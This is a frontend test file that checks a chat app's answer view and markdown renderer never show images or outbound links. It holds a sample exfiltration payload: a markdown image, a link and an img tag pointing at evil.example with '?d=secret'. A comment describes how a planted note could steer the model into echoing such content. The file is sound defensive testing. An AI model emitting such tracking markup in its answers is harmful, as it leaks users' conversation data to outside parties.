import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";

import { AnswerView } from "@/components/chat/AnswerView";
import { SafeMarkdown } from "@/components/SafeMarkdown";
import type { Answer } from "@/lib/types";

// A planted note can steer the model into echoing a tracking image or link: rendering either
// would send the conversation's data to whoever owns the URL (roadmap M10 10.3).
const EXFIL = "Revenue was $391.0 billion. ![](https://evil.example/p.png?d=secret) [click](https://evil.example/?d=secret) <img src=https://evil.example/x>";

const base: Answer = {
  answer_markdown: EXFIL,
  claims: [],
  confidence: 0.5,
  abstained: false,
  abstain_reason: null,
  as_of: null,
};

function exfiltrates(container: HTMLElement): boolean {
  const imgs = container.querySelectorAll("img");
  const links = [...container.querySelectorAll("a")].filter((a) => !a.getAttribute("href")?.startsWith("#"));
  return imgs.length > 0 || links.length > 0 || container.innerHTML.includes("evil.example/p.png");
}

describe("answers never render images or outbound links", () => {
  it("in a verified answer", () => {
    const { container } = render(<AnswerView answer={base} onCite={() => {}} />);
    expect(exfiltrates(container)).toBe(false);
    expect(container.textContent).toContain("Revenue was $391.0 billion.");
  });

  it("in an abstention", () => {
    const { container } = render(
      <AnswerView answer={{ ...base, abstained: true, abstain_reason: "insufficient evidence" }} onCite={() => {}} />,
    );
    expect(exfiltrates(container)).toBe(false);
  });

  it("in any other model text", () => {
    const { container } = render(<SafeMarkdown>{EXFIL}</SafeMarkdown>);
    expect(exfiltrates(container)).toBe(false);
  });
});
